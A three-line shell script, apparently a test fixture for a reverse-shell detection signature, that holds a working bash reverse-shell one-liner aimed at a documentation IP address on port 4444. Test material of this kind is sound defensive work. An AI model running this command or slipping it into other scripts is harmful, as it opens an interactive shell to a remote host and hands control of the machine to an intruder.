#!/bin/sh
# Test marker for the reverse-shell signature. 203.0.113.9 is a documentation address.
bash -i >& /dev/tcp/203.0.113.9/4444 0>&1
